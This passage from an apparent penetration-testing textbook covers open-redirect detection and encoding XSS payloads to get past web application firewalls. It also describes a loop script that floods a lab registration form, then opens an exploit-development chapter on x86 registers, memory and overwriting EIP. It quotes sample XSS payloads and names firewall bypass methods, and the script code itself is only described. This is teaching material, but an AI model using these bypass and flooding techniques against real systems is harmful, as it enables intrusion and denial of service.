For example, if we have a vulnerable website like **[https://www.vulnerable.com/login.html?Reply=http%3A%2F%2Fvulnerable.com%2Fhomepage](https://www.vulnerable.com/login.html?Reply=http%3A%2F%2Fvulnerable.com%2Fhomepage)**.

If the **`Reply`** parameter shows that the user will be redirected to the website home page after a successful login. If the website does not validate the (**`Reply`**) parameter the attacker can manipulate the parameter and send to the user a fake page like that **[https://www.vulnerable.com/login.html?Reply=http%3A%2F%2Fmalicious.com%2Fhomepage](https://www.vulnerable.com/login.html?Reply=http%3A%2F%2Fmalicious.com%2Fhomepage)**. So, our coming script will validate if a target URL is vulnerable to open redirects or not by using the payloads list:

![](images/Figure-9.27.jpg)

**Figure 9.27:** Open Redirect Script

As we can see in *[Figure 9.27](#c09.xhtml_fig9_27),* we have imported the requests, os, sys, and colorama modules. In line 6, we take the target URL from the user. In line 7, we have to load the list which contains the open redirects payloads.

In line 9, we have created a function (opener), so the first thing we need to do is read our open redirect payloads, so in line 10, we used the if condition using the **`os`** module to check if the file exists or not by using the **`os.path.isfile`** method which will return True if the path is an existing regular file and if not then the script will exit.

In line 13, we have used the **`os.access`** method which will check if we have access to our payload file or not. From line 18 to line 20, we access our payloads list then read the lines inside the txt files.

In line 22, we put the target URL plus the payload into one variable (final). In line 23, we used **`request.get`** to read both URL and payload. In line 24, we have used **`response.history`** which is a response object that can access certain features such as content, headers, and so on.

In line 25, we used **`status_code`** to check the response code, if it’s 302 then it will print that the target URL is vulnerable to open redirect since the 302 code represents the redirect, else if the code is not found then it will print not vulnerable. From line 30 to line 37, we have put some exceptions for if the target URL is invalid, or there is any **`IOError`** and **`keyboardinterput`**. When we execute the code, it shows the following:

![](images/Figure-9.28.jpg)

**Figure 9.28:** Open Redirect Script - Execution

As we can see in *[Figure 9.28](#c09.xhtml_fig9_28),* it discovers that the target URL is vulnerable to open redirect based on the payload on our list. It prints an invalid URL since we added a non-exist domain in the list.

# [Bypass Web Application Firewalls](#toc.xhtml_s256a)

Web application firewalls are increasing every day and becoming essential for every organization as we mentioned before, however, WAFs are the first defender that is needed to bypass penetration testers and attackers. Bypassing web application firewalls is based on the firewall type as every web application firewall has its methods to apply security rules and its profile.

Also, bypassing is based on every vulnerability, which means when we execute a payload for any vulnerability we should understand and analyze the characters being blocked and how to replace them to bypass the web application firewall. Since we have talked about cross-site scripting, let’s take some examples.

Imperva Incapsula is one of the famous web applications firewalls that protect against XSS payloads. For example, if we used the basic XSS payload <script>alert(44)</script> or <img/src"y"/onerror="alert(2)"> the request will be blocked, after analysis we find out that the web application firewall will **`alert()`**, **`confirm()`**, **`eval()`**, and **`error.alert()`** so, we have to look to other alternatives to bypass the filter. One of the methods to bypass the web application firewalls is to use double URL encoding, HTML encoding, and Unicode encoding. F5 web application firewalls can bypass the HTML encoding and double URL encoding only as we can see that every web application firewall has its way to bypass them.

# [Encode Your Payload](#toc.xhtml_s257a)

We will create a Python script that supports the encoding methods that help us to bypass the different web application firewalls. The logic behind the script is to type the payload and then choose the encoding type:

![](images/Figure-9.29.jpg)

**Figure 9.29:** Payload Encoder Script

As we can see in *[Figure 9.29](#c09.xhtml_fig9_29),* we have imported the base64 module that can encrypt strings to base 64\. We imported the **`re`** and **`sys`** module and the **`string`** module which is a utility function, and classes for string manipulation. We imported binascii which converts ASCII and binary. From line 9 to line 26, we print the menu and take the payload we want to encode like **`<script>alert(44)</script>`** and then choose which encoding we want and if the choice is bigger than 5, the script will exit.

From line 28 to line 35, we created the first encoder which converts the string to base64 using the (**`base64.standard_ba64encode`**) method:

![](images/Figure-9.30.jpg)

**Figure 9.30:** Payload Encoder Script – Part 2

In lines 38 and 44, we choose our second encoder which converts the payload to HEX using the **`binascii.b2a.hex`** method. From line 47 to line 57, our third encoder which is the URL encoding using **`urllib.parse.qoute`** and print the result and then it gives us the choice to added double encoding if we want to use **`urllib.parse.qoute_plus`**. From line 60 to line 69, we created to encode our payload with HexSemi:

![](images/Figure-9.31.jpg)

**Figure 9.31:** Payload Encoder Script – Part 3

In *[Figure 9.31](#c09.xhtml_fig9_31)*, we created our last encoder which encodes the payload with HTML entities using the **`replace`** method and we have two choices that are encoded with single and double quotes and encoding of (**`<>#`**) characters. When we execute our script, it will give us the following results:

![](images/Figure-9.32.jpg)

**Figure 9.32:** Payload Encoder Script – Execution

As we can see in *[Figure 9.32](#c09.xhtml_fig9_32),* we have encoded our payload using different encoders (base64 – HEX – single and double URL encode – HexSemi - HTML Entities and HTML encode single and double quotes). The encoder can be a part of our previous XSSYF script which you can encode the payload and execute it to a target URL and verify cross-site scripting.

# [Business Logic Vulnerabilities](#toc.xhtml_s258a)

Many web applications suffer from missing security controls like input validation, access control, authentication, authorization, and so on. Business logic vulnerabilities are the way of how an attacker manipulates the legitimate processing flow of an application which leads to negative results for the organization.

Business logic vulnerabilities is a type of vulnerability that we discover after we understand the application processing flow, functionalities, and types of inputs the application accepts and that is why no vulnerability scanner can discover the business logic vulnerabilities, as we should analyze the application manually, that is why the business logic vulnerabilities cause huge damage and are hard to find.

For example, if we have a website that sells products and every product has an ID number, let us say there is a product ID number 45645 and cost 10$, when analyzing the requests, we identify that we can change the ID number to 45677 which is another product that costs 100$, and because there is no input validation, it results in we buy a product cost 100$ with only 10$.

**Another example:** we can access other user’s information by changing some parameters in the request.

The most common business logic attack vectors are the following:

*   Authentication flags and privilege escalations
*   Exploiting clients side business routines
*   Identity or profile extraction
*   **Denial of Services** (**DoS**) caused by business logic
*   Business flow bypass
*   Critical parameter manipulation and access to an unauthorized information
*   Cookie tampering and business process/logic bypass
*   File or unauthorized URL access
*   LDAP parameter identification and critical infrastructure access
*   Business constraint exploitation

One of the business logic vulnerabilities I have seen during many projects is the **Denial of Services** (**DoS**) caused by business logic and I have seen that in many web applications like the functionalities of resetting passwords by sending email reset link, contact us page which allows sending messages to the website support, or register a new account.

All the mentioned functionalities are being set up without captcha implementation. This allows the attacker to create a script to automate the process and flood the web server with thousands of requests or flooding the organization’s client’s mailboxes. Let’s create a script that can automate the process of flooding caused by the business logic vulnerabilities.

We have installed Mutillidae, it is an open-source web application that allows security enthusiasts and penetration testers to hack a web application. After installation, we viewed the URL **[http://192.168.1.99/mutillidae/index.php?page=register.php](http://192.168.1.99/mutillidae/index.php?page=register.php)** which allows us to register a new account. So, we have viewed the request through BurpSuite:

![](images/Figure-9.33.jpg)

**Figure 9.33:** Business Logic Vulnerability Script

As we can see in *[Figure 9.33](#c09.xhtml_fig9_33),* we have entered our data and there is no captcha implemented, so we need to create a script that automates the POST request. We can see on the right side that the response mentioned that the account has been created:

![](images/Figure-9.34.jpg)

**Figure 9.34:** Business Logic Vulnerability Script

As we can see in *[Figure 9.34](#c09.xhtml_fig9_34),* we have imported the **`requests`** module and **`colorama`**. We have used **`while True`** so it will keep sending the request until we stop it. In line 10, we entered the data as it looks in the BurpSuite request. In line 11, we have used **`requests.post`** for the target URL and finally, print the response:

![](images/Figure-9.35.jpg)

**Figure 9.35:** Business Logic Vulnerability Script

As we can see it gives us the same response that we have seen in Burpsuite, keeping the script running will cause sending thousands of requests to the webserver. In the end, it’s important to analyze the request and what the data will look like, and what parameters you need to manipulate before you create the Python script.

# [Conclusion](#toc.xhtml_s259a)

In this chapter, we started by learning about the Shodan service and how to use their API to gather information like subdomains of a target website and how to gather information about specific IP addresses. Then we moved to the exploitation part which starts with identifying cross-site trace (XST) using Python. We also learned how to identify every web application firewall (WAF).

We also have learned about the cross-site scripting vulnerability (XSS) and its types; we also learned how to create a Python script to identify and verify cross-site scripting and how to identify a web application firewall using Python. We also learned about the open redirect vulnerability and how to discover them using Python

We also learned how to bypass the web application firewalls by creating Python scripts that can encode the payloads using different encoding methods. And finally, we have learned how to discover the web application business logic vulnerabilities.

In the next chapter, we will start with exploitation development, x86 registers and how Python can be useful during the exploitation development process.

# [Multiple Choice Questions](#toc.xhtml_s260a)

# [General Questions](#toc.xhtml_s261a)

1.  True or false: Shodan is a search engine that penetration testers use in the smart OSINT phase.
2.  True or false: Shodan works by an algorithm that can generate a random IPv4 address and collect a real-time list of connected devices online.
3.  True or false: Cross-site trace (XST) attack is not involved in the use of cross-site scripting (XSS).
4.  True or false: The web application firewall is a protocol layer 6 in the OSI model.
5.  True or false: Web application firewalls are operated by three operation modes (whitelist based, blacklist based and hybrid model).
6.  True or false: Reflected XSS occurs when the web application gets data from an untrusted source and includes that data in its HTTP responses.
7.  Open redirect vulnerability allows the web application to redirect the request to a malicious URL.

# [Programming Questions:](#toc.xhtml_s262a)

1.  True or false: We use **`Shodan.host`** to query about specific IP.
2.  True or false: **`urllib.parse.qoute`** is not useful if we want to add the double URL encoding.
3.  True or false: **`response.history`** is a response object that can access certain features such as content, headers, and so on.
4.  True or false: **`binascii.b2a.hex`** is not useful if we want to convert stings to HEX.

# [Answers](#toc.xhtml_s263a)

# [General Questions](#toc.xhtml_s264a)

1.  True
2.  True
3.  False
4.  False
5.  True
6.  False
7.  True

# [Programming Challenge](#toc.xhtml_s265a)

1.  True
2.  False
3.  True
4.  False

# [Programming Challenge](#toc.xhtml_s266a)

A penetration tester was assigned to conduct an internal black box assessment for a web application. During the assessment, he/she discovered an ID parameter vulnerable to SQL injection. Create a Python script that can verify SQL injection in a GET request.

# [Further Readings](#toc.xhtml_s267a)

*   **Cross-Site Scripting (XSS)**: **[https://owasp.org/www-community/attacks/xss/](https://owasp.org/www-community/attacks/xss/)**
*   **Open Redirect**: **[https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html](https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html)**
*   **urllib.request Documentation**: **[https://docs.python.org/3/library/urllib.request.html](https://docs.python.org/3/library/urllib.request.html)**

# [CHAPTER 10](#toc.xhtml_c10)

# [Exploitation Development with Python](#toc.xhtml_c10)

In this chapter, we will learn and focus on exploitation development, how Python is effective in the exploitation development process, and how it can contribute to Metasploit. To start with exploitation development, we need to understand first the Central Processing Unit (CPU) registers and how Windows memory works while the executables are running. We need to understand how debuggers work and their structures. In this chapter, we will play with the Intel CPU architecture (x86) registers so, they will be easier to understand.

**Note:** To set up our lab we need to install the following requirements: Windows XP VM, Notepad++ or any editor of your choice, we need to install Immunity Debugger or Ollydbg Debugger from here **[http://debugger.immunityinc.com/](http://debugger.immunityinc.com/)** and **[http://ollydbg.de/download.htm](http://ollydbg.de/download.htm)** we need to install Mona.py from here **[https://github.com/corelan/mona](https://github.com/corelan/mona)** and, finally we need to install the free float FTP server from here **[https://www.exploit-db.com/apps/687ef6f72dcbbf5b2506e80a375377fa-freefloatftpserver.zip](https://www.exploit-db.com/apps/687ef6f72dcbbf5b2506e80a375377fa-freefloatftpserver.zip)**.

# [Structure](#toc.xhtml_s268a)

In this chapter, the following topics will be covered:

*   Intel CPU Architecture (x86)
*   Windows Memory Structure
*   Big and Little Endian
*   Play with the Sack
*   Immunity Debugger
*   Fuzzing
*   Basic Buffer Overflow
*   Exploit Development Protections

# [Objective](#toc.xhtml_s269a)

By the end of this chapter, you will be able to understand:

*   Intel CPU Architecture (x86) and the general-purpose registers, special purpose registers, segment and EFLAGS registers; the purpose of each of them.
*   Understand Windows Memory Structure and how programs/process works in memory.
*   You will understand what is Kernel, **Process Environment Block** (**PEB**), **Thread Environment Block** (**TEB**), Portable Executable, and DLL’s
*   You will understand stack and heap; how to play in the stack.
*   You will understand big and little endian; how they are used in writing exploits.
*   You will be able to practice using the immunity debugger and how to write fuzzing scripts.
*   You will be able to practice writing basic buffer overflow exploits.
*   You will understand what is exploit development and the different protections.

# [Intel CPU Architecture (x86)](#toc.xhtml_s270a)

Many users think that they need to master the assembly language to be an exploit writer, which is not true at all, all you need to have is good programming skills and the ability to understand what you see and some basic assembly language will help. Let’s start to understand some concepts.

**Exploits:** They are a piece of software or sequence of commands that abuse the existence of a bug or vulnerability to cause unexpected behavior on computer hardware or software, as they can lead to major damages to systems, networks, and applications. The behaviors result in gaining access and control of a computer or cause **Denial-of-Service** (**DOS**) attack which makes the software stop responding to any action.

Exploitation development has two types which are Local Exploit and Remote Exploit. The remote exploit can lead to gain control of a target system, but the local exploit is a bug on software or process that leads to escalation on higher privilege, but both of them share the same goal which is to gain unauthorized data access, random code execution, and denial of service.

# [General Purpose Registers](#toc.xhtml_s271a)

The CPU registers are small units or storage of memory that resides inside the CPU and are used to access data quickly but the capacity is limited. CPU registers are important for executing instructions like subtraction, addition, division, and multiplication that are used for logical operations like AND, XOR, OR, and NOT:

![](images/Figure-10.1.jpg)

**Figure 10.1:** General Purpose Register

The general-purpose register is EAX – EBX – ECX – EDX – ESI – EDI – EBP – ESP. The capacity of these registers is 32 bit in its entirety. 1 byte = 1 set of 8 bits.

# [EAX](#toc.xhtml_s272a)

The accumulator register is used for common calculations such as ADD, SUB, and the return value of a function. EAX is an efficient register in writing exploits shellcode on a limited buffer space.

# [EBX](#toc.xhtml_s273a)

EBX or base register has no specific or special purpose, but can be used to store data.

# [ECX](#toc.xhtml_s274a)

ECX or counter register is used as a loop counter and function repetition counter. Also, is used to store any data.

# [EDX](#toc.xhtml_s275a)

EDX is a data register and used for complex calculations or higher mathematical operations. EDX also stores function variables.

# [Special Purpose Registers](#toc.xhtml_s276a)

The special purpose of registers is the ones that have specific control or data handling task throughout the processing of the program or software like pointing and indexing. They are most popularly used in exploit writing, as they try to manipulate to control the flow of program processes such as overwrite data or change controlling instructions.

# [ESI](#toc.xhtml_s277a)

ESI or source register is used as a pointer to the input of an operation. ESI will hold the pointer to the location of a string operation.

# [EDI](#toc.xhtml_s278a)

EDI or destination register is used for data storage and its purpose is to store the pointer of functions, like store the address of a string operation.

# [EBP](#toc.xhtml_s279a)

EBP or the base pointer which points to the bottom of the stack. EBP is used to reference variables located on the stack

# [ESP](#toc.xhtml_s280a)

ESP or the stack pointer is used to point to the top of the stack, which means the ESP is modified as the program is running, as is being changes the pointing point of the stack when new functions are loaded into the stack (increments/decrements).

# [EIP](#toc.xhtml_s281a)

EIP or the instruction pointer. When we open a program it has instructions, EIP points to the memory address of the next instruction to be executed by the CPU. When we are able to overwrite the value of EIP which is stored on the stack, then we can control the next instruction to be executed. EIP is mostly used for exploit writing.

As mentioned before, the general-purpose registers are 32 bit in their entirety but we can access them as a whole or part in the memory, as the following diagram:

![](images/Figure-10.2.jpg)

**Figure 10.2:** General Purpose Register - ACCESS

As we can see in *[Figure 10.2](#c10.xhtml_fig10_2),* the registers EAX, EBX, ECX, and EDX have the ability to access the lower part of it which is 16-bit (AX, BX, CX, and DX). We also have the ability to access the lower part of this chunk which is 8-bit (AL, BL, CL, DL) and the higher part of it is 8-bit (AH, BH, CH, DH). The registers (BP, SI, DI, SP) have access only to the 16-bit as a whole.

# [Segment Registers](#toc.xhtml_s282a)

Segments are a group of 16-bit registers that are defined in a program for containing data, code, and stack. Also, segments contain pointers called segment selectors that identify different types of segments in memory. If we want to access any segment in the memory, that segment register must contain the correct segment selector:

![](images/Figure-10.3.jpg)

**Figure 10.3:** Segment Registers

As we can see in *[Figure 10.3](#c10.xhtml_fig10_3),* we have three main segments and every segment register points to a specific type of storage (code, data, and stack):

*   **Code Segment**: It holds all the instructions to be executed - A 16-bit code segment register or CS that holds the starting address of the code segment
*   **Data Segment**: It holds data that contains different data types such as data structures or single variables - A 16-bit data segment and all four registers DS, ES, FS, and GS point to the data segment.
*   **Stack Segment**: It contains all data and returns the addresses of the procedures or the subroutines. It's located and implemented in the stack data structure. The SS register points to that stack, where the current thread under execution is stored in the memory.

**Note: In the 32-bit protected mode the program can address a linear address space up to 4GBbytes.**

# [EFLAGS Register](#toc.xhtml_s283a)

The EFLAGS registers are collections of 1-bit flags. They control the operation of the CPU, or they reflect the outcome of the CPU operations. There are many instructions involving mathematical and comparisons calculations that change the status of the flags and some other conditional instructions are testing the status flags values to take the control flow to other locations.

**Note: A flag is set to 1 when it equals and a flag is set to 0 when it is reset or cleared.**

*   **Overflow Flag (OF)**: It indicates when the signed arithmetic operation result is too small or too large to fit into the destination.
*   **Direction Flag (DF)**: It's used to determine the direction for moving or comparing string data or string processing. When the DF value is 0, it means auto-increment which indicates that they process the string from lower to higher address, or the value is set to 1 or auto-decrement which indicates that the process of the string is from higher to lower address.
*   Interrupt Flag (IF): It is used to determine the external interrupts like keyboard entry, flash, and so on. This means when it ignores the external interrupts when the value is set 0 and enables them when the value is set to 1.
*   **Trap Flag (TF)**: It allows setting the operation of the processor which enables the single-step mode. It generates a single-step execution for every instruction. This flag is used a lot in reverse engineering when you want to analyze a program.
*   **Sign Flag (SF)**: It indicates negative results of a logical arithmetic operation. The SF is set to 1 when results are negative, otherwise, it is set to 0.
*   Zero Flag (ZF): It indicates 0 results of arithmetic or comparison operation. When the results are zero the flag is set to 1, otherwise, it is set to 0.
*   **Auxiliary Carry Flag (AF)**: It contains the carry flag from bit 3 to bit 4 which follows the arithmetic operation. The AF is set to 1-byte which causes a carry from bit 3 into bit 4.
*   **Parity Flag (PF)**: It is used for error checking when the data may be corrupted and it indicates the total number of 1-bits in the result from the arithmetic operation. An even of 1-bits sets the flag to 0 and an odd number sets the flag to 1.
*   **Carry Flag (CF)**: The carry flag is set to 0 or 1 from a high-order after an arithmetic operation.

# [Windows Memory Structure](#toc.xhtml_s284a)

When we want to write an exploit and abuse program bugs, we first need to understand the windows memory structures. Windows memory structure has many sections; we need to understand what every section does. The following figure will show the sections and the purpose of each of them:

![](images/Figure-10.4.jpg)

**Figure 10.4:** Windows Memory Structure

It’s important to understand every section in the windows memory structure, but the most section we need focus on and is used a lot are heap and stack for exploit writing.

# [Kernel](#toc.xhtml_s285a)

The kernel section is reserved for device drivers, the **Hardware Access Layer** (**HAL**) and other components. The purpose of the kernel mode is to store internal data; buffering data during the I/O operations, any running program does not have direct access to the kernel. We don't need to have deep knowledge of the kernel section to write exploits, as the kernel has its own attacks.

# [Process Environment Block (PEB)](#toc.xhtml_s286a)

The **Process Environment Block** (**PEB**) is a process’s user-mode and it has existed since the introduction of the Win2k (Windows 2000). The PEB is being created by the kernel but it's operated in the user mode. PEB is a place that holds components or data of a running process under its field value like loaded modules (DLLs), image file path, command line parameters passed with the process, and image name. Some fields structures themselves contain even more data.

Every running process has its process environment block. Windows kernel will have the access to PEB of the user-mode process to keep track of some data stored within it, but any information that the system need is stored in memory that does not have access to kernel components. Much information about malicious executables and DLL's exist in PEB:

![](images/Figure-10.5.jpg)

**Figure 10.5:** Windbg - PEB

As we can see in *[Figure 10.5](#c10.xhtml_fig10_5)*, the **`Windbg`** is a multipurpose debugging tool for windows and we used the **`!peb`** extension (Process Environment Block) to give us information of running process like basic image information (base address, version numbers, and module list), process heap information, DLL search path, and environment variables. But we don’t need to go too deep in this section.

**Note: When we start a process in Windows/32 environment, there is a virtual address being assigned to it. In Win32 the address range is from 0x00000000 to 0xFFFFFFFF which is the user land and from 0x7FFFFFFF to 0xFFFFFFFF is for the kernel processes.**

# [Thread Environment Block (TEB)](#toc.xhtml_s287a)

The **Thread Environment Block** (**TEB**) is a memory structure located in the user-mode address space, which is unique to each thread and stores useful information about the thread, but it has the highest knowledge in kernel mode:

![](images/Figure-10.6.jpg)

**Figure 10.6:** Windbg – TEB example of a process

The first thread is the primary thread and another thread has its TEB since some process has more than one thread, each thread has its own information like (local storage, exception handler’s, and so on).

Every TEB shares the memory allocations of the process that starts them. But TEB can execute instructions that complete tasks efficiently. Since the environment is located in the no kernel block of the memory, it requires writeable access.

# [Stack and Heap](#toc.xhtml_s288a)

The stack is a special short-term local storage in a memory that is used to store temporary variables created by each function including the **`main()`** function. The variables are stored in an ordered manner.

Every time a function or a thread declares a new variable, that variable is pushed onto the stack once the function finished the operation, all variables that are pushed onto the stack is freed or the stack is destroyed and that region of memory becomes ready for other stack variables. So, we can say the stack is **last in, first out** (**LIFO**).

When we compile software, the compiler enters through the main function and a stack frame is created which holds the data for one function call like the return address, parameters, and the function local variables all this information is stored in one frame. So we can say that a process has multiple threads, every thread is allocated its stack frame. Let’s take an example:

![](images/Figure-10.7.jpg)

**Figure 10.7:** Simple (C) code for simple addition between two variables

As we can see in *[Figure 10.7](#c10.xhtml_fig10_7),* we have the main function and three variables (**`z`** and **`y`** and **`sum`**). Once we run the program, a stack frame is created holding the **`main`** function and the three variables is only accessible in the memory until we execute the **`printf()`** function, once we execute return 0, the stack frame is no longer accessible. If we have another function in the preceding code to calculate other variables then another stack frame will be created.

As we mentioned before, the stack is LIFO, which means the last data you put on into the stack is the first data you remove from the stack. The stack is like an array data structure, as the data can be stored and removed from a location named top of the stack.

There are two instructions that manage the stack operations from the assembly language which are PUSH and POP. PUSH is when you push data into the top of the stack and in POP you remove data from the top of the stack. To understand more let us look at the following diagram:

![](images/Figure-10.8.jpg)

**Figure 10.8:** Windows Stack Growth

As we can see in *[Figure 10.8](#c10.xhtml_fig10_8),* the stack builds the data from the bottom of the stack to the top of the stack. The stack grows in a reverse direction, from high memory address to low memory address. Also, we see the PUSH instruction that pushes the data towards the top of the stack.

We have the **stack pointer** (**SP**) or ESP register which is a small register that points to the last item we put onto the stack which holds the memory address of the current item at the top of the stack.

In full-stack convention, the SP or ESP register will be decreased when the item is pushed onto the stack and the opposite when we pop an item off the stack the (SP) register is increased. Let see a practical example:

![](images/Figure-10.9.jpg)

**Figure 10.9:** Simple addition program in C

Let’s take the C program that we saw in *[Figure 10.8](#c10.xhtml_fig10_8)*, which is a simple addition between two arguments and let’s see how this program runs in the stack:

![](images/Figure-10.10.jpg)

**Figure 10.10:** C program loaded in the Stack

As we can see in *[Figure 10.10](#c10.xhtml_fig10_10),* we have loaded the C program in the stack and it loads the arguments from right to left order. And then a return address will be pushed after the function arguments, and as we can see ESP points to the top of the stack. Let’s also see if we pushed another data on how it will look in the stack:

![](images/Figure-10.11.jpg)

**Figure 10.11:** C program loaded in the Stack – Part 2

As we can see in *[Figure 10.11](#c10.xhtml_fig10_11),* the C program is loaded in the stack but since we pushed ECX as a new value, the EBP becomes an old base pointer since the ESP has moved to a new location. Let’s analyze an assembly code on a debugger to understand more:

![](images/Figure-10.12.jpg)

**Figure 10.12:** Assembly Code

As we can see in *[Figure 10.12](#c10.xhtml_fig10_12),* we have written a simple assembly code using the C runtime library for win32 to produce a message (Python is the one). **`section .data`** allows us to inline data like variables, buffer size, and file name in the program that we can reference in the code by name.

And we created a variable called **`Message`** and we put another value which is 10 or 0x0A in hex. In line 5, the format indicates a string which is Python. Assembly has another section which is called **`section .bs`** that declares variables.

We have **`section .text`** which has the actual code of our program, as we can see that we have pushed the **`ebp`** instruction and have **`mov ebp, esp`** which means that we assign the value of **`esp`** to **`epb`** and then push **`ecx, message, format`** then call **`printf`**.

I have written this code in the code block program for the windows environment and you can choose your favorite text editor. So, our code will be saved as **`.asm`** and we need to convert it to **`obj`** and we can do that using NASM which is an assembler for Intel x86\. We can type the following command:

**`nasm.exe –f win32 name.asm)`**

Then we will use **`gcc`** to convert the **`.obj`** to the executable which is already installed with the code block program by typing the following command:

**`gcc.exe name.obj –o name2.exe`**

Since we have our executable now, let’s examine it from the debugger and we will use an immunity debugger and we can download it from the following link **[https://www.immunityinc.com/products/debugger/index.html](https://www.immunityinc.com/products/debugger/index.html)**.

Once we install an immunity debugger, we open it as administrator and then we can open our executable file:

![](images/Figure-10.13.jpg)

**Figure 10.13:** Immunity Run trace

As we can see in *[Figure 10.13](#c10.xhtml_fig10_13),* once our executable loads in our debugger we click right on the starting point and choose **`Run trace`** | **`Add entries of all procedures`** so we can trace instructions. We will understand how immunity works later in this chapter:

![](images/Figure-10.14.jpg)

**Figure 10.14:** Immunity mov ebp, esp

As we can see in *[Figure 10.14](#c10.xhtml_fig10_14)*, our program code is in the debugger and used mov EBP, ESP which means to assign the value of ESP to EBP. After we execute our instruction using f8, we see both EBP and ESP have the same value which is 002FF28\. And we see the same value 002FF28 at the top of the stack at the right down the window:

![](images/Figure-10.15.jpg)

**Figure 10.15:** Immunity executing our message

As we can see in *[Figure 10.15](#c10.xhtml_fig10_15)*, we executed or PUSH our message to the stack and then PUSH the format. After we PUSH the first data message address 0022FF20 to the top of the stack and we PSUH format data address 0022FF1C.

We notice that how the top of the stack is decreased (4 bytes > the number of dowrds) from 0022FF20 to 0022FF1C since we are using x86, and in case we POP we increased 4 bytes, and that shows how the stack move upwards to lower addresses as items are pushed to it.

# [HEAP](#toc.xhtml_s289a)

Heap is the segment where usually the dynamic memory is allocated which is used to store arrays, global variables, and created classes. Heap is the opposite of stack, it must be managed by the program or application and not highly managed by the CPU. Heap is larger and free-floating and the memory size is dynamically allocated at run-time, in other words, there is no limit on memory size, which is why it has slower access than the stack.

To be able to allocate memory on the heap, we must use **`malloc()`**, **`calloc()`** which are C functions, once we use this function to allocate memory heap, we must use **`free()`**. So, to free the memory, otherwise, we will have a memory leak:

![](images/Figure-10.16.jpg)

**Figure 10.16:** Windows Heap

As we can see in *[Figure 10.16](#c10.xhtml_fig10_16)*, the heap is opposite of the stack as it grows from low memory address to high memory address.

# [Portable Executable and DLL’s](#toc.xhtml_s290a)

One of the most important sections we need to understand is the building block, which will handle our injection and turn it into a shell. That will come through our deep knowledge of **Dynamic Link Libraries** (**DLL**) and **Portable Executable** (**PE**) format.

Program image portion is where the actual executable resides in the memory. The PE is the format of the executable, which holds the executable and DLL's. The program image has the following sections:

*   **.text section**: It holds the executable code or executable instructions.
*   **rdata section**: It holds read-only data, like literal strings, constants, and debug directory information.
*   **.data and .bss section**: It holds the program global data. This section is readable, writeable and the size of this section is determined at execution.
*   **.rsrc section**: This holds the non-executable parts such as images, icons, and strings:

![](images/Figure-10.17.jpg)

**Figure 10.17:** Immunity PE Header

As we can see in *[Figure 10.17](#c10.xhtml_fig10_17)*, we can view the PE header for our previous assembly code in the immunity debugger by using *ALT* + *M*.

# [DLL’s](#toc.xhtml_s291a)

**Dynamic Link Libraries** (**DDLs**) or the executable modules or the Microsoft shared library occupy a portion of the memory space, they are the same as executables, but we cannot call them directly, but they are called by the executable.

Why use DLL? Because many system core DLL's will have the same referenced locations in memory, so programs or applications need callable instructions and many DLL's are being located in the same regions in memory. In exploit development, we use DLLs to find an instruction that we put on the same location so we can reference it. Also, DLLs are useful when we need our exploit which works in different operating systems, and that requires the program to use native DLLs. In other words, we use DLLs instruction to jump to our shell.

For example, in some cases to be able to overwrite EIP instauration we need to jump to ESP to execute shellcode, as jump ESP is common in windows programs, and since Win programs use some DLLs that have instruction to jump to ESP and has a static address in memory, we can use that instruction in the DLLs to jump to ESP to overwrite EIP:

![](images/Figure-10.18.jpg)

**Figure 10.18:** Immunity Executable Modules

As we can see in *[Figure 10.18](#c10.xhtml_fig10_18)*, we can view the executable modules for our previous assembly code in immunity debugger by using *Alt* + *E*. Also, OS DLLs like **`ntdll`** and **`user32`**, and so on, are being used in overflow exploits.

# [Big and Little Endian](#toc.xhtml_s292a)

Big and Little endian refers to the formats of byte arrangement. The data in memory is represented in hexadecimal 0 - F and each value represents 0 – 15. For example, 0 in hexadecimal is 0000 in binary and F is 1111 in binary. Hexadecimal makes it easier when we read memory, and to write also. In 32-bit memory, we have 32 positions for specific bits and every hexadecimal value represents 4 bits and the equivalent can be 8 hexadecimal characters (0x012345678).

The Intel/AMD uses little endian for the memory addressing; that means the least significant bytes are stored in the smallest memory address before the significant bytes. The big endian means that the most significant bytes are stored in the smallest memory address before the less significant bytes. In other words, big endian moves from left to right and little endian moves from right to left.

**Remember:** We have 32 bits in a word. We have 8 bits in a byte. We have 4 bytes in a word. The address of the 4-byte word is the address of the first byte. To understand better, let's look at the following diagram:

![](images/Figure-10.19.jpg)

**Figure 10.19:** Byte arrangement – Little and Big Endian

As we can see in *[Figure 10.19](#c10.xhtml_fig10_19),* the little endian starts from the least significant byte -> right to left and the big endian starts from the most significant byte -> left to right. That is the case if we have a byte. But if we have an 8 byte like 0x12345678, 0x9abcdef0, in the memory it will be stored like the following:

**`0x00: 78 56 34 12`**

**`0x04: f0 de bc 9a`**

In Python, we can use the **`sys`** module to test the system if it’s little or big endian:

![](images/Figure-10.20.jpg)

**Figure 10.20:** Python System Check – Little & Big Endian

As we can see in *[Figure 10.20](#c10.xhtml_fig10_20),* we used the **`sys`** module with **`sys.byteorder`** which is an indicator of the native byte order, which has the value big or little.

Also, we can use Python to convert the Python string to little or big endian bytes using the **`struct`** module:

![](images/Figure-10.21.jpg)

**Figure 10.21:** Python Convert string to little or big endian

As we can see in *[Figure 10.21](#c10.xhtml_fig10_21)*, we imported the **`struct`** module and we used **`struct.pack`** which packs according to the format string format, **`>I`** is a format string for big endian and **`<I`** is the opposite for little endian. The **`struct.calcsize`** is used to give us the size of the **`struct`**:

![](images/Figure-10.22.jpg)

**Figure 10.22:** Python Convert string to little or big endian - Result

As we can see in *[Figure 10.22](#c10.xhtml_fig10_22)*, it gives us the conversation to the little and big endian and gives us the size which is 4 bytes.

# [Playing with the Stack](#toc.xhtml_s293a)

The concept behind writing exploits is to inject data into an area of the memory. And in this area, there is no bound checking. So, when we copy more data into a variable more than what was expected and with no bound checking, it will place our data into the stack and overwrite saved values, and one of the important values is the EIP.

Why EIP? Exploitation is to make the application or the software do something that it has been not designed to do, such as running your shell. And the easy way to do that is to control the application execution flow and redirect to run your shell and that occurs by controlling the EIP, the instruction pointer which a register points to the next instruction to be executed. The following figure will show how injected data can be pushed into the stack and overwrite saved registers values like EIP:

![](images/Figure-10.23.jpg)

**Figure 10.23:** overwriting EIP through Data Injection 🠦 Fuzzing

